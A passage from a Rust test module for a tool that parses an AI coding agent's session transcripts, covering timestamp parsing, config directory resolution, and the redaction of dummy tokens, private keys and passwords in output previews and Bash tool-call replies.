            rfc3339_unix_seconds("2001-09-09T00:46:40.000-01:00"),
            Some(1_000_000_000.0)
        );
        assert_eq!(rfc3339_unix_seconds("2001-09-09 01:46:40"), None);
        assert_eq!(rfc3339_unix_seconds("garbage"), None);
        assert_eq!(rfc3339_unix_seconds("2001-13-09T01:46:40.000Z"), None);
    }

    #[test]
    fn config_directory_follows_the_launch_environment() {
        // #2668 review: recovery reads the transcript where the launched
        // harness was told to write, not where this process would.
        assert_eq!(
            config_directory_in(&["CLAUDE_CONFIG_DIR=/launch".to_owned()], &[]),
            Some(PathBuf::from("/launch"))
        );
        assert_eq!(
            config_directory_in(
                &[
                    "CLAUDE_CONFIG_DIR=/launch".to_owned(),
                    "HOME=/home2".to_owned()
                ],
                &["CLAUDE_CONFIG_DIR".to_owned()]
            ),
            Some(PathBuf::from("/home2/.claude"))
        );
    }

    #[test]
    fn output_previews_are_bounded_and_masked() {
        let text = format!(
            "line 1\tx\ntoken=hunter2\nkey ghp_{} end\ncommit 0123456789abcdef0123456789abcdef01234567\n{}\n6\n7\n8\n9\n\n",
            "a".repeat(30),
            "y".repeat(400)
        );
        let (preview, lines) = output_preview(&text, 8);
        assert_eq!(lines, 9);
        assert_eq!(preview.len(), 8);
        assert_eq!(preview[0], "line 1 x");
        assert_eq!(preview[1], "token=***");
        assert_eq!(preview[2], "key *** end");
        assert!(preview[3].contains("0123456789abcdef"), "{preview:?}");
        assert!(preview[4].len() <= PREVIEW_LINE_BYTES + 3);
        let (preview, _) = output_preview("ok\n-----BEGIN OPENSSH PRIVATE KEY-----\nb3Bl\n", 8);
        assert_eq!(preview, vec!["ok", "*** (private key withheld)"]);
        assert_eq!(
            mask_output_line("AbCdEfGh1234567890AbCdEfGh12345678"),
            "***"
        );
        assert_eq!(output_preview("  \n", 8), (Vec::new(), 0));
    }

    #[test]
    fn bash_sends_carry_their_reply() {
        let assistant = json!({"type": "assistant", "message": {"content": [
            {"type": "tool_use", "id": "t2", "name": "Bash",
             "input": {"command": "agent-teams reply tm-9 --text 'done, password: x1'"}}]}});
        let Signal::ToolStarted { reply, .. } = &parse(&assistant)[0] else {
            panic!()
        };
        let reply = reply.as_ref().unwrap();
        assert_eq!(reply.channel, "team");
        assert_eq!(reply.text.as_deref(), Some("done, password: ***"));
    }
}
